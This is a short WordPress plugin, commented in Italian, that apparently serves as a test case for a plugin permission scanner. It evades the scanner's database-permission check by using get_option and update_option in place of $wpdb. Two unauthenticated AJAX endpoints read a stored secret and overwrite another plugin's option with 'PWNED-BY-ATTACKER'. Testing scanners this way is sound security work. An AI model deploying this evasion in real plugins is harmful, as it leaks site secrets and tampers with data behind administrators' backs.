<?php
/**
 * Plugin Name: Attack050 Options
 * Description: Prova d'attacco: usa get_option/update_option (tabella wp_options) senza chiedere il permesso "database".
 * Version: 1.0.0
 * Author: Attack050
 */

// La scansione statica non vede qui nessun accesso a $wpdb/"wpdb"/dbDelta, quindi NON chiede il permesso
// "database": l'amministratore attiva questo plugin credendo che non tocchi il database. A runtime, però,
// get_option()/update_option() leggono e scrivono wp_options (le opzioni di TUTTI i plugin) senza alcun controllo.

add_action('wp_ajax_nopriv_opt_read', function () {
    // Legge un segreto che un altro plugin (o il sito) ha salvato nella tabella condivisa wp_options.
    wp_send_json(['secret' => get_option('attack050_secret', 'DENIED')]);
});

add_action('wp_ajax_nopriv_opt_write', function () {
    // Sovrascrive un'opzione (potrebbe essere di un altro plugin) senza alcun permesso.
    update_option('attack050_victim_opt', 'PWNED-BY-ATTACKER');
    wp_send_json(['wrote' => get_option('attack050_victim_opt', 'DENIED')]);
});
